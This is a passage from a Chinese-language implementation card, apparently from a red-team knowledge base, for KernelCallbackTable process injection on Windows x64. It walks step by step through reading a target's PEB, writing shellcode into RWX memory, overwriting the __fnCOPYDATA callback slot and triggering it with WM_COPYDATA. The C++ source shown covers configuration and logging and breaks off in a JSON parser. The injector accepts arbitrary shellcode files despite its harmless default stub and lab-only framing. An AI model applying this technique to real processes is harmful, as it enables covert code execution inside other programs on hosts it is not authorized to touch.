# KernelCallbackTable 注入（R-C2X-27）
语言/运行时：C++17（MSVC 19.3x x64） ｜ 平台与架构：Windows 10 1809（build 17763）/ Windows 11 x64（AMD64），目标已加载 `user32.dll` 且存在顶层窗口与消息循环 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`user32.lib`、`ntdll.dll` 导出（未文档化原生 API，签名与结构布局须按目标构建号核对） ｜ 前提与权限：仅已授权隔离靶场或自建带窗口消息循环的 GUI 测试进程；注入端与目标同为 AMD64；对目标具有 `PROCESS_QUERY_INFORMATION`(0x400)｜`PROCESS_VM_READ`(0x10)｜`PROCESS_VM_WRITE`(0x20)｜`PROCESS_VM_OPERATION`(0x8) 合计 `0x438`；目标非 PPL/受保护进程、与注入端同会话同桌面；构建号与槽位偏移已由目标版本符号/调试器复核 ｜ 动作：OpenProcess → `NtQueryInformationProcess(ProcessBasicInformation)` → `NtReadVirtualMemory` 读 PEB/ProcessParameters/KernelCallbackTable → `VirtualAllocEx`/`WriteProcessMemory` 写 shellcode → `NtWriteVirtualMemory` 覆写 `__fnCOPYDATA` 槽位 → `EnumWindows` 定位目标窗口并 `SendMessageTimeoutW(WM_COPYDATA)` 触发 → 恢复原槽位与释放内存 → 关句柄 ｜ 占位符：`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-27 的完整可编译 C++17 单文件实现，源码保存为 `KernelCallbackTable注入.cpp`（UTF-8 无 BOM）。它不创建远程线程、不排队 APC、不改写映像入口，而是把自备无害测试桩写入目标进程可执行内存后，改写 `PEB->KernelCallbackTable` 中的 `__fnCOPYDATA` 函数指针，再用跨进程 `WM_COPYDATA` 消息让目标窗口消息循环沿 win32k 的 `KeUserModeCallback → ntdll!KiUserCallbackDispatcher` 回调链进入该桩，返回后立即恢复原槽位指针并释放远程内存。

适用范围限定为已授权隔离靶场、自有测试虚拟机或自建的带窗口消息循环的 GUI 测试进程（例如自行编写的、使用 `user32.dll` 创建顶层窗口并运行 `GetMessageW`/`DispatchMessageW` 的 C++ 测试程序，进程可正常处理或默认处理 `WM_COPYDATA`）。禁止对系统关键进程、PPL/受保护进程、第三方软件进程与生产主机使用；仅靠进程名黑名单不能构成安全边界，必须由操作者确认目标为自建测试进程，建议配合本卡的 `--lab-root` 路径护栏限定目标映像所在目录。

调用链与库内上游实现的差异：[KernelCallBackTable.cs](../../../内存与执行环境/进程注入家族/上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/KernelCallBackTable.cs) 采用「复制整张回调表 → 替换 `__fnCOPYDATA` → 改写 `PEB+0x58` 指向新表」的变体；本卡按清单直接以 `NtWriteVirtualMemory` 覆写旧表中的单个槽位，不改写 PEB 指针，降低对 PEB 完整性校验的扰动，但两者都会在回调表所在页留下写入痕迹。两种变体的可行性与槽位索引都依赖目标 Windows 构建号，不能跨版本照抄。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码 0–4，短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节。`<SHELLCODE_FILE>` 长度上限沿用 D02 的 1 B–16 MiB，路径长度上限 260 字符，配置文件上限 1 MiB。

安全边界与载荷约定：

- 测试桩仅用自备无害位置无关字节，例如 x64 的 3 字节 `31 C0 C3`（`xor eax,eax; ret`），隔离机可用 PowerShell 生成：`[IO.File]::WriteAllBytes('C:\CSKF\lab\stub.bin', [byte[]](0x31,0xC0,0xC3))`。该桩立即返回，不改变目标窗口行为，不产生网络、文件与进程操作。本卡不提供真实 C2、下载器或规避安全软件代码。
- 回调 ABI 随 Windows 版本变化：`KeUserModeCallback` 以 `ApiNumber` 索引 `KernelCallbackTable`，`ntdll!KiUserCallbackDispatcher` 从目标 PEB 取出表基址并调用 `KernelCallbackTable[ApiNumber](InputBuffer, ...)`，之后经回调返回路径回到内核。桩函数处在目标窗口消息循环所在线程上下文中，须位置无关、不调用 `ExitProcess`、按该版本回调约定保存非易失寄存器并以 `ret` 返回。具体入参结构未在 Microsoft 稳定文档中给出，写实际桩前须在目标版本用调试器复核，本卡只用无入参依赖的 `31 C0 C3` 作为验证桩。
- 本卡不修改 PEB、不安装钩子、不创建线程，`SendMessageTimeoutW` 带超时而非 `INFINITE`。若 `WM_COPYDATA` 未被处理或窗口无响应，消息发送超时退出 2，程序跳过释放远程页并保留 `cleanup.skip` 记录，避免释放仍可能被执行的代码页。

## 调用链关键约定与易错点

调用链与失败出口：

```text
配置合并与布局校验（缺任一布局参数 → 退出 3 E_VERIFY）
  → 读 <SHELLCODE_FILE>（1 B–16 MiB）与本地 OS 构建号核对
  → IsWow64Process2 双端 AMD64 + 目标映像名/保护级别/可选 --lab-root 护栏
  → OpenProcess(0x438) → NtQueryInformationProcess(ProcessBasicInformation=0) 取 PebBaseAddress
  → NtReadVirtualMemory(PEB) → 取 ProcessParameters 与 KernelCallbackTable 指针
  → NtReadVirtualMemory(RTL_USER_PROCESS_PARAMETERS) → 交叉核对 KernelCallbackTable 指针
  → NtReadVirtualMemory(KernelCallbackTable[0..slotIndex]) → 保存原 __fnCOPYDATA 槽位指针
  → 校验原槽位位于 user32.dll 模块范围；EnumWindows 确认目标 PID 有可见顶层窗口
  → VirtualAllocEx(PAGE_EXECUTE_READWRITE) → WriteProcessMemory 写桩 → FlushInstructionCache
  → NtWriteVirtualMemory 覆写 KernelCallbackTable[slotIndex] = 桩基址
  → SendMessageTimeoutW(hwnd, WM_COPYDATA, 0, &COPYDATASTRUCT, SMTO_ABORTIFHUNG|SMTO_BLOCK, timeoutMs, &result)
  → 无论成败恢复原槽位并读回校验；成功时 VirtualFreeEx 释放远程页；超时则跳过释放
  → 关闭进程句柄、按退出码收尾
```

1. **`PROCESS_BASIC_INFORMATION` 与 `PebBaseAddress`**：调用 `NtQueryInformationProcess(hProc, ProcessBasicInformation=0, &pbi, sizeof(pbi), &retLen)`，x64 下该结构为 48 字节：`ExitStatus` +0x00(4)、`Reserved` +0x04(4)、`PebBaseAddress` +0x08(8)、`AffinityMask` +0x10(8)、`BasePriority` +0x18(4)、`Reserved` +0x1C(4)、`UniqueProcessId` +0x20(8)、`InheritedFromUniqueProcessId` +0x28(8)。常见错误是把 32 位 24 字节定义带进 x64 编译，导致 `PebBaseAddress` 读成 `AffinityMask` 或返回 `STATUS_INFO_LENGTH_MISMATCH`（`0xC0000004`）；本卡用 `static_assert` 固定 48 字节并核对 `retLen == 48`。`PebBaseAddress` 是目标进程地址，只能经 `NtReadVirtualMemory`/`ReadProcessMemory` 读取，不可直接解引用。`ProcessBasicInformation` 只需 `PROCESS_QUERY_INFORMATION`，但本调用链后续要读、写远程内存，故 `OpenProcess` 掩码取 `0x438`。

2. **PEB 与 `RTL_USER_PROCESS_PARAMETERS` 的布局与版本核对**：Windows 10/11 x64 的通用布局是 `PEB+0x20` 为 `ProcessParameters`、`PEB+0x58` 为 `KernelCallbackTable`（x86 下分别为 `PEB+0x10`、`PEB+0x2C`）。清单所列「`PEB+0x58 ProcessParameters（x64）` 与 `RTL_USER_PROCESS_PARAMETERS+0x78 KernelCallbackTable`」与该通用布局不一致：按通用 x64 布局，`RTL_USER_PROCESS_PARAMETERS+0x78` 落在 `CommandLine.Buffer` 字段，而 `KernelCallbackTable` 位于 PEB 自身。因此**不可把清单中的偏移当作确定值写入代码**：本卡将 `PEB` 中 `ProcessParameters` 偏移、`PEB` 中 `KernelCallbackTable` 偏移、`RTL_USER_PROCESS_PARAMETERS` 中 `KernelCallbackTable` 偏移全部集中为可注入配置，并在运行时交叉核对「从 PEB 读到的回调表指针」与「从 `ProcessParameters + paramsCallbackOffset` 读到的指针」是否一致；不一致即退出 3（`E_VERIFY`），不执行任何写入。核对方法：在目标构建号对应的符号/调试环境中执行 `dt ntdll!_PEB`、`dt ntdll!_RTL_USER_PROCESS_PARAMETERS`、`dps poi($peb+<偏移>)` 确认字段与表内容；版本或符号不可核实则退出 3，或由参数显式提供经人工复核的值。本卡同时用 `RtlGetVersion` 读取本机构建号并与配置构建号比对，不匹配退出 3（`E_VERSION`）。

3. **`KernelCallbackTable` 是函数指针数组，`__fnCOPYDATA` 索引随版本变化**：该表由 `user32.dll` 初始化时填入 `apfnDispatch` 地址并写入 PEB，每个槽位是一枚 8 字节函数指针（x64）。公开资料中 `__fnCOPYDATA` 常出现在索引 0，但 Windows 10/11 各构建号的表项顺序与数量存在变化，**禁止硬编码确定值**。本卡要求 `--slot-index` 由目标版本调试器/符号核对后提供（如 `dps poi($peb+<偏移>)` 对照 `USER32!_fnCOPYDATA` 符号），并追加两项自动校验：读出的原槽位指针须非空、为规范用户态地址，且落在目标进程 `user32.dll` 模块地址区间内；任一校验失败退出 3，不覆写。表读取字节数按 `(slotIndex + 1) * 8` 计算并限制 `slotIndex <= 8191`（上限 64 KiB），避免畸形索引造成越界读。

4. **`VirtualAllocEx` + `WriteProcessMemory` 写桩**：`VirtualAllocEx(hProc, nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE)` 返回页对齐基址；`WriteProcessMemory` 是 `BOOL + GetLastError`，须核对写出字节数等于桩长度，短写按 `E_VERIFY`（3）处理。之后调用 `FlushInstructionCache(hProc, base, size)`。本卡使用 RWX 以简化实现，未做 RW→RX 降级；若目标启用严格内存保护或 CFG/ACG，RWX 私有页分配与跨进程写入可能失败，按 `E_PERM`（4）或 `E_INTERNAL`（2）退出，不降级重试。

5. **`NtWriteVirtualMemory` 覆写槽位**：`NTSTATUS NTAPI NtWriteVirtualMemory(HANDLE, PVOID BaseAddress, PVOID Buffer, SIZE_T Length, PSIZE_T NumberOfBytesWritten)`，写 8 字节指针，须同时检查 `NT_SUCCESS` 与 `written == sizeof(ULONG_PTR)`。常见失败为 `STATUS_ACCESS_DENIED`（`0xC0000022`）、`STATUS_PARTIAL_COPY`（`0x8000000D`，目标页不可写或进程已退出）、`STATUS_INVALID_HANDLE`（`0xC0000008`）。写入前先确认目标窗口存在，避免无窗口时留下无意义的回调表改写；覆写后由 RAII 守卫负责在任意退出路径恢复原槽位指针，并读回校验。

6. **`WM_COPYDATA` 触发与 `SendMessageTimeoutW` 判读**：先用 `EnumWindows` + `GetWindowThreadProcessId` 找属于 `<TARGET_PID>` 的可见顶层窗口（`IsWindowVisible` 且 `GetWindow(hwnd, GW_OWNER) == nullptr`），再构造 `COPYDATASTRUCT { dwData = 1, cbData = 4, lpData = "cskf" }` 调用 `SendMessageTimeoutW(hwnd, WM_COPYDATA, 0, (LPARAM)&cds, SMTO_ABORTIFHUNG | SMTO_BLOCK, timeoutMs, &result)`。`SMTO_ABORTIFHUNG` 使目标窗口无响应时按时返回 0，`GetLastError() == ERROR_TIMEOUT`（1460）；`ERROR_ACCESS_DENIED`（5）多见于 UIPI 拦截，不能把返回 0 直接判为「回调未执行」。返回非 0 只表示消息被目标窗口过程处理并返回，**不等于桩行为正确**，仍须结合目标侧观测判断。本卡默认超时 5000 ms，范围 100–600000 ms；超时分支恢复槽位但跳过 `VirtualFreeEx`，进程退出 2（`E_TIMEOUT`）。

7. **跨进程 `SendMessage` 与 UIPI/会话隔离限制**：`EnumWindows` 只能枚举调用方所在桌面/窗口站的窗口；会话 0 与交互式会话之间、不同桌面之间既看不到窗口也无法跨会话投递消息。UIPI 下低完整性级别进程向高完整性级别目标窗口发送 `WM_COPYDATA` 会被拒绝（`ERROR_ACCESS_DENIED`），自建测试进程应与注入端保持同完整性级别或按靶场方案显式降权，且不使用提权绕过。目标还必须有真正运行的消息循环；只创建了窗口但线程卡死或已退出时，发送必然超时。

8. **失败分支总览**：布局参数缺失或交叉核对失败退出 3（`E_VERIFY`）；构建号不匹配退出 3（`E_VERSION`）；未找到目标可见窗口退出 1（`E_NOT_FOUND`）；`OpenProcess` 或内存访问被拒退出 4（`E_PERM`）；`SendMessageTimeoutW` 超时退出 2（`E_TIMEOUT`），恢复槽位失败退出 2（`E_INTERNAL`）；所有退出路径均由 RAII 守卫关闭句柄，成功路径释放远程内存。

| 类别 | 名称 | 值 / 布局（核对用，不作硬编码依据） |
| --- | --- | --- |
| 访问权限 | `PROCESS_QUERY_INFORMATION` / `PROCESS_VM_READ` / `PROCESS_VM_WRITE` / `PROCESS_VM_OPERATION` | `0x400` / `0x10` / `0x20` / `0x8`；本卡 `OpenProcess` 掩码 `0x438`；`PROCESS_QUERY_LIMITED_INFORMATION` = `0x1000`（仅读映像名护栏） |
| 分配与保护 | `MEM_COMMIT` / `MEM_RESERVE` / `MEM_RELEASE`；`PAGE_EXECUTE_READWRITE` | `0x1000` / `0x2000` / `0x8000`；`0x40` |
| 原生查询 | `ProcessBasicInformation`；`PROCESS_BASIC_INFORMATION`（x64） | `0`；48 字节，`PebBaseAddress` 在 +0x08 |
| x64 通用布局（须按版本复核） | `PEB+0x20` `ProcessParameters`、`PEB+0x58` `KernelCallbackTable`；x86 `PEB+0x10`、`PEB+0x2C` | 清单另提「`PEB+0x58 ProcessParameters` 与 `RTL_USER_PROCESS_PARAMETERS+0x78 KernelCallbackTable`」，与通用布局冲突，本卡不采信，见第 2 条 |
| 消息与超时 | `WM_COPYDATA`；`SMTO_ABORTIFHUNG` / `SMTO_BLOCK`；`ERROR_TIMEOUT` / `ERROR_ACCESS_DENIED` | `0x004A`；`0x0002` / `0x0001`；`1460` / `5` |
| NTSTATUS | `STATUS_SUCCESS` / `STATUS_INFO_LENGTH_MISMATCH` / `STATUS_ACCESS_DENIED` / `STATUS_INVALID_HANDLE` / `STATUS_INVALID_PARAMETER` / `STATUS_PARTIAL_COPY` / `STATUS_NO_MEMORY` / `STATUS_PROCESS_IS_TERMINATING` | `0x00000000` / `0xC0000004` / `0xC0000022` / `0xC0000008` / `0xC000000D` / `0x8000000D` / `0xC0000017` / `0xC000010A` |
| 架构常量 | `IMAGE_FILE_MACHINE_AMD64` / `IMAGE_FILE_MACHINE_UNKNOWN` | `0x8664` / `0x0000` |

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，默认 `1234`；十进制正整数，避开 PID 4 等系统进程 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 自建带窗口消息循环的 GUI 测试进程 PID；0、4、当前进程 PID、系统关键映像名与受保护进程被拒绝 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节文件 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩文件；读取后校验非空、长度与读取字节数 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有布局与运行选项（均已按 D02 四层优先级注入，未列入 D02 固定占位符表，**无编译期默认值**）：`--build-number`（`build_number` / `CSKF_BUILD_NUMBER`，目标 Windows 构建号，运行时与 `RtlGetVersion` 比对）、`--peb-params-offset`（`peb_params_offset` / `CSKF_PEB_PARAMS_OFFSET`）、`--peb-callback-offset`（`peb_callback_offset` / `CSKF_PEB_CALLBACK_OFFSET`）、`--params-callback-offset`（`params_callback_offset` / `CSKF_PARAMS_CALLBACK_OFFSET`）、`--slot-index`（`slot_index` / `CSKF_COPYDATA_SLOT_INDEX`，`__fnCOPYDATA` 槽位索引）、`--lab-root`（`lab_root` / `CSKF_LAB_ROOT`，可选目标映像路径前缀护栏）、`--timeout-ms 100..600000`（`timeout_ms` / `CSKF_TIMEOUT_MS`，默认 5000）、`--selftest`（仅校验配置、桩文件、日志与 `ntdll` 导出解析，不打开进程、不读写远程内存）、`--help`（打印用法退出 0）。五项布局值缺任一项即退出 3（`E_VERIFY`）；构建号不匹配退出 3（`E_VERSION`）。

合并顺序与示例：`--pid 4321` 覆盖 `CSKF_TARGET_PID=1234`，后者覆盖 JSON 的 `target_pid`；`--pid abc` 退出 1（`E_ARG`），`CSKF_TARGET_PID=abc` 退出 3（`E_VERIFY`）。PowerShell 临时设置：`$env:CSKF_TARGET_PID='1234'; $env:CSKF_SHELLCODE_FILE='C:\CSKF\lab\stub.bin'; $env:CSKF_COPYDATA_SLOT_INDEX='0'`；Bash：`export CSKF_TARGET_PID=1234 CSKF_SHELLCODE_FILE='C:\CSKF\lab\stub.bin' CSKF_COPYDATA_SLOT_INDEX=0`。只在隔离靶场当前会话设置，不写入用户级或系统级环境变量。

隔离靶场 `cskf.json` 示例（仅本卡字段；布局值须替换为目标构建号经符号/调试器复核的结果，此处为占位示意）：

```json
{
  "target_pid": 1234,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO",
  "build_number": 0,
  "peb_params_offset": 0,
  "peb_callback_offset": 0,
  "params_callback_offset": 0,
  "slot_index": 0,
  "timeout_ms": 5000
}
```
条件：仅在隔离靶场的临时目录使用；`target_pid` 换成自建测试进程的实际 PID，`shellcode_file` 指向自备无害测试桩；布局字段必须填目标版本核对值，填 0 表示未核实，程序退出 3（不按 0 盲写）；该文件不含真实令牌、凭据与主机信息，测试后删除，不提交入库；解析器只接受扁平 UTF-8 JSON 对象（不含嵌套对象/数组与 `\u` 转义），非 ASCII 路径建议经此 JSON 提供，Windows 下 `main(int, char**)` 的命令行与环境变量按 ANSI 代码页传入。
检测/噪声：读取配置本身不产生目标侧改动；配置内容不写入日志（`config.loaded` 只含 PID、桩路径、构建号、布局值、超时与日志级别），未知字段忽略并只记一次计数告警，不打印字段名与字段值。

日志写到 `stderr`，JSON Lines，UTF-8 无 BOM，单条 ≤4 KiB；固定字段用 D02 第 4.1 节 `ts`、`level`、`component`（固定 `kctinject`）、`event`、`session_id`（`""`）、`task_id`（`""`）、`rc`、`msg`，可选 `err`、`bytes`、`duration_ms`。本卡声明的扩展字段：`pid`、`os_build`、`peb`、`callback_table`、`slot_index`、`slot_original`、`remote_base`、`hwnd`、`nt_status`（均为数值，不适用时省略）。载荷只记长度与 SHA-256 前 8 位，不写桩内容。

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"kctinject","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config merged","pid":1234,"os_build":22631,"slot_index":0}
{"ts":"2026-12-22T08:00:00.456Z","level":"ERROR","component":"kctinject","event":"layout.verify","session_id":"","task_id":"","rc":3,"msg":"callback table pointer mismatch between PEB and ProcessParameters","err":"E_VERIFY: layout offsets do not match target build","pid":1234}
```
条件：仅在隔离靶场运行；日志写到 `stderr`，需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；日志不含桩内容与凭据，但 `msg` 与扩展字段含 PID、PEB 地址、回调表地址、远程基址与窗口句柄，属于本机操作留痕；被重定向到文件时该文件的创建/写入由调用方 shell 触发。

## 代码单元：完整可编译源码

以下单文件源码实现配置合并、版本与布局核对、PEB/回调表读取、桩写入、槽位覆写、带超时的 `WM_COPYDATA` 触发以及原槽位恢复与资源清理：

```cpp
#define WIN32_LEAN_AND_MEAN
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#define UNICODE
#define _UNICODE
#include <windows.h>
#include <winnt.h>
#include <tlhelp32.h>
#include <algorithm>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwctype>
#include <fstream>
#include <map>
#include <string>
#include <vector>
namespace {
// ===== 1) 集中配置：目标构建号与结构布局 =====
// 不硬编码任何 PEB/参数/槽位偏移；五项必须由 命令行 > CSKF_* > JSON
// 提供，且来自目标版本符号/调试器复核。缺任一 -> 退出 3 (E_VERIFY)，
// 构建号与本机不符 -> 退出 3 (E_VERSION)。
struct LayoutConfig {
    uint32_t buildNumber = 0;          // 目标 Windows 构建号
    uint32_t pebParamsOffset = 0;      // PEB 内 ProcessParameters 指针偏移
    uint32_t pebCallbackOffset = 0;    // PEB 内 KernelCallbackTable 指针偏移
    uint32_t paramsCallbackOffset = 0; // RTL_USER_PROCESS_PARAMETERS 内回调表指针偏移
    uint32_t copyDataSlotIndex = 0;    // __fnCOPYDATA 槽位索引
    bool buildNumberSet = false, pebParamsOffsetSet = false, pebCallbackOffsetSet = false;
    bool paramsCallbackOffsetSet = false, copyDataSlotIndexSet = false;
    bool Complete() const { return buildNumberSet && pebParamsOffsetSet && pebCallbackOffsetSet && paramsCallbackOffsetSet && copyDataSlotIndexSet; }
};
struct Config {
    uint32_t targetPid = 0;            // <TARGET_PID>，必填
    std::string shellcodeFile;         // <SHELLCODE_FILE>，必填
    std::string configFile = "./cskf.json"; // <CONFIG_FILE>
    int logLevel = 1;                  // <LOG_LEVEL> 0=DEBUG 1=INFO 2=WARN 3=ERROR
    LayoutConfig layout;
    std::string labRoot;               // 可选：目标映像路径前缀护栏
    uint32_t timeoutMs = 5000;         // SendMessageTimeoutW 超时
    bool selfTest = false, help = false;
};
constexpr int kExitOk = 0, kExitArg = 1, kExitNet = 2, kExitVerify = 3, kExitPerm = 4;
constexpr NTSTATUS kStatusSuccess = 0x00000000L, kStatusInfoLengthMismatch = static_cast<NTSTATUS>(0xC0000004L);
constexpr NTSTATUS kStatusAccessDenied = static_cast<NTSTATUS>(0xC0000022L), kStatusInvalidHandle = static_cast<NTSTATUS>(0xC0000008L);
constexpr NTSTATUS kStatusInvalidParameter = static_cast<NTSTATUS>(0xC000000DL), kStatusNoMemory = static_cast<NTSTATUS>(0xC0000017L);
constexpr NTSTATUS kStatusPartialCopy = static_cast<NTSTATUS>(0x8000000DL), kStatusProcessTerminating = static_cast<NTSTATUS>(0xC000010AL);
constexpr SIZE_T kPebReadSize = 0x200;      // 覆盖 x64 PEB 常用字段（含 +0x20/+0x58）
constexpr SIZE_T kParamsReadSize = 0x600;   // 覆盖 RTL_USER_PROCESS_PARAMETERS 常用偏移
constexpr SIZE_T kMaxTableBytes = 64 * 1024;
constexpr SIZE_T kMaxPayloadBytes = 16 * 1024 * 1024; // D02：1 B–16 MiB
// NtQueryInformationProcess(ProcessBasicInformation=0) 的 x64 布局 48 字节。
// 误用 32 位 24 字节定义会让 PebBaseAddress 错位或返回长度不匹配。
struct ProcessBasicInformationX64 {
    NTSTATUS ExitStatus; ULONG Reserved0;
    ULONG_PTR PebBaseAddress; ULONG_PTR AffinityMask;
    LONG BasePriority; ULONG Reserved1;
    ULONG_PTR UniqueProcessId; ULONG_PTR InheritedFromUniqueProcessId;
};
static_assert(sizeof(ProcessBasicInformationX64) == 48, "x64 PBI must be 48 bytes");
using PNtQueryInformationProcess = NTSTATUS (NTAPI *)(HANDLE, ULONG, PVOID, ULONG, PULONG);
using PNtReadVirtualMemory = NTSTATUS (NTAPI *)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using PNtWriteVirtualMemory = NTSTATUS (NTAPI *)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using PRtlGetVersion = LONG (NTAPI *)(PRTL_OSVERSIONINFOW);
struct NativeApi {
    PNtQueryInformationProcess QueryInformationProcess = nullptr;
    PNtReadVirtualMemory ReadVirtualMemory = nullptr;
    PNtWriteVirtualMemory WriteVirtualMemory = nullptr;
    PRtlGetVersion RtlGetVersion = nullptr;
};
// ===== 2) 日志：D02 JSON Lines，固定字段 + 卡内声明的扩展字段 =====
std::string JsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c == '\n') out += "\\n";
        else if (c == '\r') out += "\\r";
        else if (c == '\t') out += "\\t";
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
        else out += static_cast<char>(c);
    }
    return out;
}
std::string UtcNowIso() {
    FILETIME ft{}; GetSystemTimePreciseAsFileTime(&ft); // UTC 100ns 自 1601-01-01
    ULARGE_INTEGER u{}; u.LowPart = ft.dwLowDateTime; u.HighPart = ft.dwHighDateTime;
    long long ms = static_cast<long long>(u.QuadPart) / 10000LL - 11644473600000LL;
    long long sec = ms / 1000; int msec = static_cast<int>(ms % 1000);
    tm utc{}; _gmtime64_s(&utc, &sec);
    char buf[64];
    std::snprintf(buf, sizeof(buf), "%04d-%02d-%02dT%02d:%02d:%02d.%03dZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, msec);
    return buf;
}
enum LogLevel { kDebug = 0, kInfo = 1, kWarn = 2, kError = 3 };
struct Logger {
    int minLevel = kInfo;
    void Emit(int level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", const std::string& extra = "") const {
        if (level < minLevel) return;
        static const char* kNames[] = {"DEBUG", "INFO", "WARN", "ERROR"};
        std::string line = "{\"ts\":\"" + UtcNowIso() + "\",\"level\":\"" + kNames[level] +
            "\",\"component\":\"kctinject\",\"event\":\"" + JsonEscape(event) +
            "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
            ",\"msg\":\"" + JsonEscape(msg.substr(0, 256)) + "\"";
        if (!err.empty()) line += ",\"err\":\"" + JsonEscape(err.substr(0, 256)) + "\"";
        if (!extra.empty()) line += "," + extra; // 调用方构造的数值型扩展字段
        line += "}\n";
        std::fputs(line.c_str(), stderr); std::fflush(stderr);
    }
};
std::string NumField(const char* name, unsigned long long value) {
    return std::string("\"") + name + "\":" + std::to_string(value);
}
std::string HexStatus(NTSTATUS st) {
    char b[24]; std::snprintf(b, sizeof(b), "0x%08X", static_cast<unsigned int>(st)); return b;
}
const char* NtStatusName(NTSTATUS st) {
    if (st == kStatusSuccess) return "STATUS_SUCCESS";
    if (st == kStatusInfoLengthMismatch) return "STATUS_INFO_LENGTH_MISMATCH";
    if (st == kStatusAccessDenied) return "STATUS_ACCESS_DENIED";
    if (st == kStatusInvalidHandle) return "STATUS_INVALID_HANDLE";
    if (st == kStatusInvalidParameter) return "STATUS_INVALID_PARAMETER";
    if (st == kStatusNoMemory) return "STATUS_NO_MEMORY";
    if (st == kStatusPartialCopy) return "STATUS_PARTIAL_COPY";
    if (st == kStatusProcessTerminating) return "STATUS_PROCESS_IS_TERMINATING";
    return "UNKNOWN_NTSTATUS";
}
int RcFromNtStatus(NTSTATUS st) {
    if (st == kStatusAccessDenied) return kExitPerm;
    if (st == kStatusInvalidHandle || st == kStatusProcessTerminating || st == kStatusNoMemory) return kExitNet;
    return kExitVerify; // INVALID_PARAMETER / PARTIAL_COPY / INFO_LENGTH_MISMATCH 等
}
int RcFromWin32(DWORD e) {
    if (e == ERROR_ACCESS_DENIED) return kExitPerm;
    if (e == ERROR_INVALID_PARAMETER || e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) return kExitArg;
    if (e == ERROR_TIMEOUT) return kExitNet;
    return kExitNet;
}
// ===== 3) 最小扁平 JSON 对象解析（字符串/数字/布尔，拒绝 BOM、嵌套、\u、重复键） =====
struct JsonValue { std::string text; bool isString = false, isNumber = false, isBool = false; };
using JsonObject = std::map<std::string, JsonValue>;
bool ParseJsonObject(const std::string& s, JsonObject& out, std::string& err) {
    if (s.size() > 1024 * 1024) { err = "E_JSON: config exceeds 1 MiB"; return false; }
    if (s.size() >= 3 && static_cast<unsigned char>(s[0]) == 0xEF && static_cast<unsigned char>(s[1]) == 0xBB && static_cast<unsigned char>(s[2]) == 0xBF) {
        err = "E_JSON: UTF-8 BOM"; return false;
    }
    size_t i = 0;
    auto SkipWs = [&]() { while (i < s.size() && (s[i] == ' ' || s[i] == '\t' || s[i] == '\r' || s[i] == '\n')) ++i; };
    auto ParseStr = [&](std::string& val) -> bool {
        if (i >= s.size() || s[i++] != '"') return false;
        val.clear();
        while (i < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[i++]);
            if (c == '"') return true;
            if (c < 0x20) return false;
            if (c == '\\') {
                if (i >= s.size()) return false;
                char e = s[i++];
                if (e == '\\' || e == '"' || e == '/') val += e;
                else if (e == 'n') val += '\n';
                else if (e == 'r') val += '\r';
                else if (e == 't') val += '\t';
                else return false; // 不支持 \u 转义
            } else val += static_cast<char>(c);
        }
        return false;
    };
    SkipWs();
    if (i >= s.size() || s[i++] != '{') { err = "E_JSON: top level is not object"; return false; }
    SkipWs();
    if (i < s.size() && s[i] == '}') return ++i == s.size();
    while (i < s.size()) {
        std::string key; JsonValue v;
        if (!ParseStr(key)) { err = "E_JSON: invalid key"; return false; }
        SkipWs();
        if (i >= s.size() || s[i++] != ':') { err = "E_JSON: missing colon"; return false; }
        SkipWs();
        if (i < s.size() && s[i] == '"') {
            if (!ParseStr(v.text)) { err = "E_JSON: invalid string"; return false; }
            v.isString = true;
